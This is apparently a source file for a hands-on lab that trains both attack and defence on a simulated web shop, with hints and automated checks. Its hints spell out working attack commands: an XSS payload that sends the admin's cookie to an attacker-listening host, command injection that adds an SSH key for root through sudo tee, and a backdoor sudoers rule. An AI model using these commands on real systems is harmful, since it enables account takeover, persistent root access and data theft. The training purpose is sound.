import { attacker, shopHost, detectors, customers, opsUser, opsSudo, strong } from '../../engine/kit.js';
import { purple, purpleRows } from '../../engine/purple.js';
import { strip, rand } from '../../engine/util.js';
import { flagFor, rootOnly, START, submitStep } from '../helpers.js';

const SHOP = 'http://shop.tayri.lab',
  IPS = ['10.10.10.20', '10.10.20.20'],
  CUSTOMER = '198.51.100.14';
const SAFE = {
  unsafe_sql: 'no',
  escape_html: 'yes',
  check_invoice_owner: 'yes',
  safe_downloads: 'yes',
  ping_tool: 'off',
};
const blue = (p) => p.w.purple.side === 'blue';
/* the first run is the one that `defend` shows */
const replays = (p) => p.w.purple.runs.slice(1);
/* the step between the halves */
const change = {
  do: 'You have what you came for. Now change sides: the same network is yours to protect, and somebody else has found the way you took. Watch them repeat it.',
  hint: 'defend',
  check: blue,
};
const finish = submitStep(
  'Run `labcheck`. It plays your attack back once more, checks your repairs, and gives you the flag when all is well. Then submit it.',
  'labcheck',
);

/* ---- pt-key: a folder that the web server hands out straight from the disk ---- */
const OLD = '/var/www/shop/old',
  LEAKED = 'KEY-deploy-laptop',
  ROBOT = 'KEY-nightly-build',
  KEY_FILE = `-----BEGIN OPENSSH PRIVATE KEY-----\n${LEAKED}\n-----END OPENSSH PRIVATE KEY-----\n`;
const missing = { status: 404, body: '<h1>404 Not Found</h1>' };
const listing = (q, h) =>
  h.fs.get(OLD)
    ? {
        body: `<h1>Index of /old</h1>\n${h.fs
          .list(OLD)
          .map((n) => `<a href="/old/${n}">${n}</a>`)
          .join('\n')}\n`,
      }
    : missing;
const fileAt = (path) => (q, h) => {
  const f = h.fs.get(path);
  if (!f) return missing;
  if (!h.fs.can(h.users['www-data'], path, 'r')) return { status: 403, body: '<h1>403 Forbidden</h1>' };
  return { body: f.content, headers: { 'Content-Type': 'text/plain' } };
};
const oldFolder = {
  '/old': listing,
  '/old/': listing,
  '/old/deploy.key': fileAt(`${OLD}/deploy.key`),
  '/old/README.txt': fileAt(`${OLD}/README.txt`),
};

/* ---- pt-session: the administrator, who reads every review in a browser ---- */
const SESSIONS = '/var/lib/php/sessions',
  ADMIN_PC = '10.10.10.40';
function administrator(w, h, pass) {
  let sid = null,
    busy = false;
  const open = (path, x = {}) => w.http(ADMIN_PC, { url: SHOP + path, cookies: sid ? { session: sid } : {}, ...x });
  const visit = async () => {
    if (busy || w.dead) return;
    busy = true;
    try {
      if (!sid || !h.fs.get(`${SESSIONS}/sess_${sid}`)) {
        const r = await open('/login', { method: 'POST', body: `user=admin&pass=${pass}` });
        sid = r.headers?.['Set-Cookie']?.match(/session=(\w+)/)?.[1] || null;
      }
      const page = (await open('/reviews')).body || '';
      /* what the browser does with a script it finds in the page */
      for (const [js] of page.matchAll(/<script\b[^>]*>[\s\S]*?<\/script>|<\w+[^>]*\son\w+=[^>]*>/gi)) {
        const to = js.match(/https?:\/\/[^'"`\s+<>$]+/)?.[0];
        if (sid && to && /document\.cookie/.test(js)) await w.http(ADMIN_PC, { url: `${to}session=${sid}` });
      }
    } finally {
      busy = false;
    }
  };
  w.ready = visit();
  w.every(3000, visit);
  w.on((e) => {
    if (e.type === 'review') w.after(600, visit);
  });
}
const stolen = (w) =>
  w.purple.tape.flatMap((r) => [...strip(r.out).matchAll(/session=([a-f0-9]{32})/g)].map((m) => m[1]));
const sessionsLeft = (w) => stolen(w).some((s) => w.hosts.web01.fs.get(`${SESSIONS}/sess_${s}`));

/* ---- pt-backdoor: every way into a machine, and with `was` only the new ones ---- */
function doorsOf(h, was) {
  const inside = (d) => h.fs.list(d).map((n) => `${d}/${n}`),
    rules = (f) =>
      h.fs
        .read(f)
        .split('\n')
        .filter((l) => l.trim() && l[0] !== '#'),
    out = [];
  const add = (id, text) => out.push({ id, text });
  for (const u of Object.values(h.users)) {
    if (!u.locked && !u.nologin) add(`account ${u.name}`, `the account ${u.name}`);
    for (const l of rules(`${u.home}/.ssh/authorized_keys`)) add(`key ${u.name} ${l}`, `a new login key for ${u.name}`);
  }
  for (const f of [...inside('/etc/cron.d'), ...inside('/var/spool/cron'), '/etc/crontab'])
    for (const l of rules(f)) add(`job ${l}`, `a scheduled job in ${f}`);
  for (const l of rules('/etc/sudoers')) add(`sudo ${l}`, `a sudo rule: ${l}`);
  for (const f of h.fs.walk('/')) {
    const n = h.fs.get(f);
    if (n.type === 'f' && n.mode & 0o4000) add(`suid ${f}`, `the SUID program ${f}`);
  }
  return was ? out.filter((d) => !was.has(d.id)) : out;
}
const added = (p) => doorsOf(p.host('web01'), p._mission._was);
/* the prize was read again after a new login, with a second door in place */
const cameBack = (w) =>
  w.data.back != null && w.purple.tape.slice(w.data.back - 1).some((r) => /nora,4410 7725/.test(strip(r.out)));
const teeRule = (h) => /^\s*www-data\s/m.test(h.fs.read('/etc/sudoers'));

/* ---- pt-jump ---- */
const leakShut = (h) => {
  const d = h.users.deploy;
  return !d || d.locked || d.nologin || d.pass !== 'dragon2025' || h.sshConf.passwordauthentication === 'no';
};
const files = (w, from, port) => w.reach(from, '10.10.20.30', port).state === 'open';

export const PURPLE = [
  {
    id: 'pt-key',
    track: 'Purple Team',
    level: 2,
    time: 18,
    siem: true,
    title: 'Steal a key, then make it useless',
    brief: `Attackers are called the **red team**, and defenders the **blue team**. When both work on the same attack, that is **purple team** work, and here you are both.\n\nFirst you break into the shop at \`shop.tayri.lab\`. Somebody moved the website to a new server and left an old folder behind. Your prize is the customer list in the home folder of **deploy**.\n\nThen you change sides. The commands you typed come back at you from other addresses, and your job is to stop them. Every trick you use now is one you have to beat later.`,
    build(w) {
      this._flag = flagFor('key-revoked');
      attacker(w);
      shopHost(w, {
        ips: IPS,
        users: { ...opsUser, deploy: { pass: strong(), keys: [`${LEAKED} deploy@laptop`, `${ROBOT} robot@build01`] } },
        sudoers: opsSudo,
        site: { secret: 'nothing here', routes: oldFolder },
        conf: SAFE,
        files: {
          [`${OLD}/deploy.key`]: {
            c: KEY_FILE,
          },
          [`${OLD}/README.txt`]: {
            c: 'Copied here for the move. The key logs in as deploy.\nDelete this folder when we are done!\n',
          },
          '/home/deploy/customers.csv': {
            c: 'name,email,card\nnora,nora@mail.lab,4410\nsam,sam@mail.lab,9034\nines,ines@mail.lab,7718\n',
            owner: 'deploy',
            mode: 0o600,
          },
        },
      });
      detectors(w);
      customers(w);
      purple(w, {
        prize: 'list',
        finds: [
          { id: 'folder', name: 'the list of old files', re: /href="\/old\/deploy\.key"/ },
          {
            id: 'key',
            name: 'the login key',
            re: new RegExp(`^${LEAKED}$|saved \\S+ \\(${KEY_FILE.length} bytes\\)`, 'm'),
          },
          { id: 'list', name: 'the customer list', re: /nora@mail\.lab,4410/ },
        ],
        route: [
          { line: `curl -s -o /tmp/k ${SHOP}/old/deploy.key` },
          { line: 'chmod 600 /tmp/k' },
          { line: 'ssh -i /tmp/k deploy@shop.tayri.lab' },
          { line: 'cat customers.csv' },
        ],
      });
      return START;
    },
    async audit(w) {
      const h = w.hosts.web01,
        keys = h.fs.read('/home/deploy/.ssh/authorized_keys'),
        leak = await w.http(CUSTOMER, { url: `${SHOP}/old/deploy.key` }),
        d = h.users.deploy;
      return [
        [leak.status !== 200, 'the website no longer hands out the key'],
        [!keys.includes(LEAKED), 'the stolen key opens nothing on web01'],
        [
          keys.includes(ROBOT) && h.sshConf.pubkeyauthentication !== 'no' && !!d && !d.nologin,
          'the key of the nightly build still works',
        ],
        ...(await purpleRows(w)),
      ];
    },
    steps: [
      {
        do: 'Look for folders the website does not link to. One of them should have been deleted long ago. Then look inside it.',
        hint: `gobuster dir -u ${SHOP} -w /usr/share/wordlists/dirs.txt   then   curl ${SHOP}/old`,
        check: (p) => p.w.purple.has('folder'),
      },
      {
        do: 'There is a private key in there. Save it on your machine as `deploy.key`, and close its permissions so that only you can read it. SSH refuses a key that others can read.',
        hint: `curl -s -o deploy.key ${SHOP}/old/deploy.key   then   chmod 600 deploy.key`,
        check: (p) => {
          const { fs } = p.host('tayri');
          return fs.walk('/').some((f) => !(fs.get(f).mode & 0o077) && fs.read(f).includes(LEAKED));
        },
      },
      {
        do: 'Log in as **deploy** with the key, and read `customers.csv`.',
        hint: 'ssh -i deploy.key deploy@shop.tayri.lab   then   cat customers.csv',
        check: (p) => p.w.purple.has('list'),
      },
      change,
      {
        do: 'Find the attack in the web log of **web01**. Which **file** did the attacker take from the website?',
        hint: 'ssh ops@web01   then   sudo grep 203.0.113 /var/log/nginx/access.log   A 200 means the server handed the page over.',
        ask: {
          accept: ['deploy.key', '/old/deploy.key', 'old/deploy.key'],
          why: 'One ordinary request. To the server it was a file like any other, and the only alert came later, for the login.',
          nope: 'Look at the lines with 200 in them. One of them asks for a key.',
        },
      },
      {
        do: 'Delete the old folder on web01, so that nobody else finds the key. Then play your attack back.',
        hint: 'sudo rm -r /var/www/shop/old   then   replay',
        check: (p) => replays(p).length > 0 && !p.host('web01').fs.get(`${OLD}/deploy.key`),
      },
      {
        do: 'The leak is closed, and they still got in: whoever took the key has a copy. So the **lock** has to change. Take that key off the list of keys that may log in as deploy. The other one belongs to the nightly build and has to stay.',
        hint: `sudo cat /home/deploy/.ssh/authorized_keys   then   sudo sed -i '/laptop/d' /home/deploy/.ssh/authorized_keys   then   replay`,
        check: (p) => {
          const k = p.file('web01', '/home/deploy/.ssh/authorized_keys');
          return blue(p) && !k.includes(LEAKED) && k.includes(ROBOT);
        },
      },
      finish,
    ],
  },
  {
    id: 'pt-session',
    track: 'Purple Team',
    level: 3,
    time: 22,
    siem: true,
    title: 'Take over a login without the password',
    brief: `After you log in, a website gives your browser a **session cookie**. It works like a wristband at a festival: whoever wears it gets in, and nobody asks for the ticket again.\n\nThe shop prints reviews exactly as visitors wrote them. If a review contains a script, it runs in the browser of everyone who opens the page. That is **stored XSS**, and the administrator reads new reviews every few seconds.\n\nYour prize is the customer export on \`/admin\`. Your address is \`10.10.14.5\`, and you need **two terminals** (**Alt+Enter**). Afterwards you change sides, and your own attack comes back.`,
    build(w) {
      this._flag = flagFor('session-ended');
      const pass = strong();
      attacker(w);
      const h = shopHost(w, {
        ips: IPS,
        users: opsUser,
        sudoers: opsSudo,
        site: {
          users: [
            { name: 'admin', pass, role: 'admin' },
            { name: 'nora', pass: strong(), role: 'customer' },
          ],
          secret: `Customer export: ${rand(1100, 1900)} names and addresses.`,
          sessDir: SESSIONS,
        },
        conf: { ...SAFE, escape_html: 'no' },
      });
      h.fs.mkdirp(SESSIONS);
      detectors(w);
      customers(w);
      administrator(w, h, pass);
      w.data.posted = [];
      w.on((e) => {
        if (e.type === 'review' && /<\w+/.test(e.body || '')) w.data.posted.push(e.body);
      });
      purple(w, {
        prize: 'export',
        finds: [
          { id: 'cookie', name: 'the session of the administrator', re: /session=([a-f0-9]{32})/ },
          { id: 'export', name: 'the customer export', re: /Customer export: \d+/ },
        ],
        route: [
          { line: 'python3 -m http.server 8000', second: true },
          {
            line: `curl -d "author=guest" --data-urlencode "body=<script>fetch('http://10.10.14.5:8000/?'+document.cookie)</script>" ${SHOP}/reviews`,
            wait: 3200,
          },
          (tape) => ({ line: `curl -b "session=${tape[0].out.match(/session=(\w+)/)?.[1]}" ${SHOP}/admin` }),
        ],
      });
      return START;
    },
    async audit(w) {
      const h = w.hosts.web01;
      return [
        [!!h.svc.nginx.active && !h.site.vuln.xss, 'the shop prints reviews as text, and nginx was restarted'],
        [!sessionsLeft(w), 'the stolen session has ended'],
        [h.fs.get(SESSIONS)?.type === 'd', 'people can still log in'],
        ...(await purpleRows(w)),
      ];
    },
    steps: [
      {
        do: 'Post a review with a piece of HTML in it, such as `<b>hello</b>`. Then open the reviews and look at the source. Does the page keep your `<b>`?',
        hint: `curl -d "author=me" --data-urlencode "body=<b>hello</b>" ${SHOP}/reviews   then   curl ${SHOP}/reviews`,
        check: (p) => p.cmds.some((c) => /reviews/.test(c.line) && p.w.data.posted.some((b) => c.out.includes(b))),
      },
      {
        do: 'It does, so a script survives too. Get ready to receive what it sends: in a second terminal (**Alt+Enter**), start a small web server and leave it running.',
        hint: 'python3 -m http.server 8000',
        check: (p) => p.w.purple.has('cookie') || [...p.w.listeners.keys()].some((k) => k.startsWith('10.10.14.5:')),
      },
      {
        do: 'In the first terminal, post a review with a script that sends the cookie of its reader to your server. Then watch the second terminal. The administrator is the next reader.',
        hint: `curl -d "author=me" --data-urlencode "body=<script>fetch('http://10.10.14.5:8000/?'+document.cookie)</script>" ${SHOP}/reviews`,
        check: (p) => p.w.purple.has('cookie'),
      },
      {
        do: 'A session arrived in the second terminal. Open `/admin` and send it along as your own cookie.',
        hint: `curl -b "session=PASTE-IT-HERE" ${SHOP}/admin`,
        check: (p) => p.w.purple.has('export'),
      },
      change,
      {
        do: 'Look at the Alerts window: nothing about this attack. Nobody guessed a password, and no rule knows what happened. Search the web log of **web01** for the attacker. Which **page** did they send their script to?',
        hint: 'ssh ops@web01   then   sudo grep 203.0.113 /var/log/nginx/access.log   Sending something to a page is a POST.',
        ask: {
          accept: ['/reviews', 'reviews', 'post /reviews', `${SHOP}/reviews`, 'shop.tayri.lab/reviews'],
          why: 'They wrote a review, and then a stranger opened /admin with the right cookie.',
          nope: 'Look for the word POST. The page is right behind it.',
        },
      },
      {
        do: 'Make the shop print reviews as plain text. Set `escape_html` to **yes** in `/etc/shop/shop.conf` and restart nginx. Then play your attack back.',
        hint: `sudo sed -i 's/escape_html = no/escape_html = yes/' /etc/shop/shop.conf   then   sudo systemctl restart nginx   then   replay`,
        check: (p) => {
          const h = p.host('web01');
          return replays(p).length > 0 && !!h.svc.nginx.active && !h.site.vuln.xss;
        },
      },
      {
        do: 'The script is harmless now, but the wristband it already stole still works. The server keeps one file for every open session, in `/var/lib/php/sessions`. Delete them all: everybody has to log in again, and the thief cannot.',
        hint: 'sudo ls /var/lib/php/sessions   then   sudo rm /var/lib/php/sessions/sess_*   then   replay',
        check: (p) => blue(p) && !sessionsLeft(p.w),
      },
      finish,
    ],
  },
  {
    id: 'pt-jump',
    track: 'Purple Team',
    level: 4,
    time: 22,
    siem: true,
    title: 'Jump to the next machine, then cut the path',
    brief: `The first machine an attacker reaches is rarely the one they want. They look around for a way to the next one. That is called **lateral movement**, and it works because machines inside a network trust each other.\n\nAn old password leak contains a login for the web shop, \`shop.tayri.lab\`: user **deploy**, password **dragon2025**. Nobody ever changed it. Your prize is the payroll, on a machine you cannot reach from outside.\n\nThen you change sides and defend both machines against what you just did.`,
    build(w) {
      this._flag = flagFor('path-cut');
      attacker(w);
      shopHost(w, {
        ips: IPS,
        users: { ...opsUser, deploy: { pass: 'dragon2025', gecos: 'Deploy' } },
        sudoers: opsSudo,
        site: { secret: 'nothing here' },
        conf: SAFE,
        files: {
          '/home/deploy/.ssh/files_key': {
            c: '-----BEGIN OPENSSH PRIVATE KEY-----\nKEY-web01-backup\n-----END OPENSSH PRIVATE KEY-----\n',
            owner: 'deploy',
            mode: 0o600,
          },
          '/home/deploy/backup-notes.txt': {
            c: 'The shop is copied to files01 every night, over port 873.\nTo look at the copies by hand:\n  ssh -i ~/.ssh/files_key backup@files01\n',
            owner: 'deploy',
          },
        },
      });
      const account = () => `LAB-4471-${rand(1000, 9999)}`;
      w.addHost({
        name: 'files01',
        ips: ['10.10.20.30'],
        role: 'File server',
        users: { ...opsUser, backup: { pass: strong(), keys: ['KEY-web01-backup backup@web01'], gecos: 'Backup' } },
        sudoers: opsSudo,
        services: [{ name: 'ssh' }, { name: 'rsync', product: 'rsync', version: '3.2.7', port: 873 }],
        files: {
          '/srv/shop-copy/shop.conf': { c: 'copy of the shop settings\n', owner: 'backup' },
          '/srv/payroll/2026.csv': {
            c: `name,role,account,salary\nnora,support,${account()},3100\nsam,warehouse,${account()},2900\n`,
          },
        },
      });
      detectors(w);
      customers(w);
      purple(w, {
        prize: 'pay',
        finds: [
          { id: 'note', name: 'the way to the file server', re: /files_key backup@files01/ },
          { id: 'pay', name: 'the payroll', re: /support,LAB-4471-\d+/ },
        ],
        route: [
          { line: 'ssh deploy@shop.tayri.lab', answers: ['dragon2025'] },
          { line: 'ssh -i ~/.ssh/files_key backup@files01' },
          { line: 'cat /srv/payroll/2026.csv' },
        ],
      });
      return START;
    },
    async audit(w) {
      const { web01, files01 } = w.hosts;
      return [
        [!!files01.svc.ssh.active && !files(w, '10.10.20.20', 22), 'web01 can no longer log in to files01'],
        [files(w, '10.10.20.5', 22), 'your console still can'],
        [files(w, '10.10.20.20', 873), 'the nightly copy on port 873 still gets through'],
        [leakShut(web01), 'the leaked password opens nothing'],
        ...(await purpleRows(w)),
      ];
    },
    steps: [
      {
        do: 'Log in to the shop server with the leaked password.',
        hint: 'ssh deploy@shop.tayri.lab   The password is dragon2025.',
        check: (p) => p.w.purple.tape.some((r) => r.now?.host === 'web01'),
      },
      {
        do: 'Look around in this account. Somebody wrote down how to get to another machine. What is that machine **called**?',
        hint: 'ls -la   then   cat backup-notes.txt',
        ask: {
          accept: ['files01', 'backup@files01', '10.10.20.30'],
          why: 'The key for it lies in the same account, so whoever has deploy has files01 as well.',
          nope: 'It is the name after the @ in the notes.',
        },
      },
      {
        do: 'Your own computer cannot reach that machine, but web01 can. Jump over from there, and read the payroll in `/srv/payroll`.',
        hint: 'ssh -i ~/.ssh/files_key backup@files01   then   cat /srv/payroll/2026.csv',
        check: (p) => p.w.purple.has('pay'),
      },
      change,
      {
        do: 'Start where the damage is. Log in to **files01** and read its login log. From which **address** did the thief log in as backup?',
        hint: 'ssh ops@files01   then   sudo grep Accepted /var/log/auth.log',
        ask: {
          accept: ['10.10.20.20', 'web01'],
          why: 'That is web01, one of your own machines. Seen from here the attack looked like a colleague. Only the log of web01 shows the address from outside.',
          nope: 'Look at a line for the user backup. The address comes after the word "from".',
        },
      },
      {
        do: 'Cut the path. On files01, let in SSH only from your console, `10.10.20.5`, and port **873** only from web01, `10.10.20.20`, for the nightly copy. Then switch the firewall on.',
        hint: 'sudo ufw allow from 10.10.20.5 to any port 22   then   sudo ufw allow from 10.10.20.20 to any port 873   then   sudo ufw enable',
        check: (p) =>
          blue(p) && !files(p.w, '10.10.20.20', 22) && files(p.w, '10.10.20.5', 22) && files(p.w, '10.10.20.20', 873),
      },
      {
        do: 'Play your attack back, and read how far it gets.',
        hint: 'replay',
        check: (p) => replays(p).some((r) => !r.ok),
      },
      {
        do: 'The payroll is safe, but they still get into web01. Close the first door too: give **deploy** on web01 a new password, one that is in no leak.',
        hint: 'exit   then   ssh ops@web01   then   sudo passwd deploy',
        check: (p) => blue(p) && leakShut(p.host('web01')),
      },
      finish,
    ],
  },
  {
    id: 'pt-backdoor',
    track: 'Purple Team',
    level: 5,
    time: 30,
    siem: true,
    title: 'Hide a back door, then hunt it down',
    brief: `An attacker who got in once wants to get in again, even after the hole is repaired. So they leave **back doors**: an account, a key, a scheduled job.\n\nThe shop, \`shop.tayri.lab\`, has a forgotten ping tool at \`/admin/ping\` that runs whatever you put behind a \`;\`. This time it is worth more, because somebody gave the web server a **sudo** rule. Your prize is \`/root/vault/cards.csv\`.\n\nChoose your back door well. When you change sides, you have to find every trace of it, and an attacker with your habits comes back to use it.`,
    build(w) {
      this._flag = flagFor('house-clean');
      attacker(w, {
        files: {
          '/home/learner/.ssh/id_ed25519.pub': { c: 'ssh-ed25519 KEY-learner learner@tayri\n', owner: 'learner' },
        },
      });
      const h = shopHost(w, {
        ips: IPS,
        users: opsUser,
        sudoers: [...opsSudo, 'www-data ALL=(ALL) NOPASSWD: /usr/bin/tee'],
        site: { openPing: true, secret: 'nothing here' },
        conf: { ...SAFE, ping_tool: 'on' },
        files: {
          '/etc/cron.d/logrotate': { c: '25 6 * * * root /usr/sbin/logrotate /etc/logrotate.conf\n' },
          '/root/vault/cards.csv': rootOnly('name,card\nnora,4410 7725 1180 3391\nsam,9034 5512 0087 4126\n'),
          '/root/.ssh/authorized_keys': rootOnly('ssh-ed25519 KEY-office-safe admin@office\n'),
        },
      });
      detectors(w);
      customers(w);
      this._was = new Set(doorsOf(h).map((d) => d.id));
      const P = purple(w, {
        prize: 'cards',
        wait: () => (cameBack(w) ? '' : 'first leave a second way in, log in through it and read the cards again.'),
        finds: [
          { id: 'rule', name: 'the sudo rule of the web server', re: /NOPASSWD: \/usr\/bin\/tee/ },
          { id: 'cards', name: 'the card numbers', re: /nora,4410 7725/ },
        ],
        route: [
          {
            line: `curl -s --data-urlencode 'host=127.0.0.1; echo "ssh-ed25519 KEY-learner me" | sudo tee -a /root/.ssh/authorized_keys' ${SHOP}/admin/ping`,
          },
          { line: 'ssh root@shop.tayri.lab' },
          { line: 'cat /root/vault/cards.csv' },
        ],
      });
      /* a second visit counts if it starts with a new login, after a second door was made */
      w.on((e) => {
        if (e.type === 'login' && P.side === 'red' && doorsOf(h, this._was).length > 1) w.data.back ??= P.tape.length;
      });
      return START;
    },
    async audit(w) {
      const h = w.hosts.web01,
        [left] = doorsOf(h, this._was);
      return [
        [!h.site.vuln.cmdi, 'the ping tool is off, and nginx was restarted'],
        [!teeRule(h), 'the web server may not use sudo'],
        [!left, left ? `there is still ${left.text}` : 'nothing is left that was not there before'],
        [
          h.fs.read('/root/.ssh/authorized_keys').includes('KEY-office-safe') && h.sshConf.permitrootlogin !== 'no',
          'the emergency key of the office still works',
        ],
        ...(await purpleRows(w)),
      ];
    },
    steps: [
      {
        do: 'Run a command of your own through the ping tool: ask which programs the web server may start with `sudo`.',
        hint: `curl -d "host=127.0.0.1; sudo -l" ${SHOP}/admin/ping`,
        check: (p) => p.w.purple.has('rule'),
      },
      {
        do: '`tee` writes its input into a file, and with sudo it writes as **root**. Use it to add your public key, in `~/.ssh/id_ed25519.pub`, to the keys that may log in as root.',
        hint: `curl --data-urlencode 'host=127.0.0.1; echo "ssh-ed25519 KEY-learner me" | sudo tee -a /root/.ssh/authorized_keys' ${SHOP}/admin/ping`,
        check: (p) => p.w.purple.has('cards') || added(p).length > 0,
      },
      {
        do: 'Log in as root and read the card numbers in `/root/vault/cards.csv`.',
        hint: 'ssh root@shop.tayri.lab   then   cat /root/vault/cards.csv',
        check: (p) => p.w.purple.has('cards'),
      },
      {
        do: 'Somebody will find that key. Leave a second way in that does not need it, for example an account with a harmless name that may use sudo.',
        hint: `useradd helper   then   passwd helper   then   echo "helper ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers`,
        check: (p) => added(p).length > 1,
      },
      {
        do: 'Log out and prove that it works: come back through your new door and read the card numbers again.',
        hint: 'exit   then   ssh helper@shop.tayri.lab   then   sudo cat /root/vault/cards.csv',
        check: (p) => cameBack(p.w),
      },
      change,
      {
        do: 'Find out how they became root. Which **program** did the user www-data start with sudo on **web01**?',
        hint: 'ssh ops@web01   then   sudo grep www-data /var/log/auth.log',
        ask: {
          accept: ['tee', '/usr/bin/tee', 'sudo tee'],
          why: 'A program that can write any file as root is as good as the root password.',
          nope: 'It is at the end of the line, after COMMAND=.',
        },
      },
      {
        do: 'Close the hole. Switch `ping_tool` **off** in `/etc/shop/shop.conf`, restart nginx, and remove the sudo rule of www-data. Then play your attack back.',
        hint: `sudo sed -i 's/ping_tool = on/ping_tool = off/' /etc/shop/shop.conf   then   sudo systemctl restart nginx   then   sudo sed -i '/www-data/d' /etc/sudoers   then   replay`,
        check: (p) => {
          const h = p.host('web01');
          return replays(p).length > 0 && !!h.svc.nginx.active && !h.site.vuln.cmdi && !teeRule(h);
        },
      },
      {
        do: 'The hole is closed, and they walk in all the same, through what you left behind. Remove all of it, but leave the key of the office alone. Mind the order: as long as one door lets them become root, they can put the others back.',
        hint: `sudo cat /root/.ssh/authorized_keys   then   sudo sed -i '/KEY-learner/d' /root/.ssh/authorized_keys   then   cat /etc/passwd   then   sudo userdel -r helper   then   sudo sed -i '/helper/d' /etc/sudoers   then   replay`,
        check: (p) => blue(p) && !added(p).length && replays(p).some((r) => !r.ok),
      },
      finish,
    ],
  },
];
/* the attack is over once the sides are changed, whichever steps it went without */
for (const { steps } of PURPLE)
  for (const s of steps.slice(0, steps.indexOf(change)))
    if (s.check) {
      const done = s.check;
      s.check = (p) => blue(p) || done(p);
    }
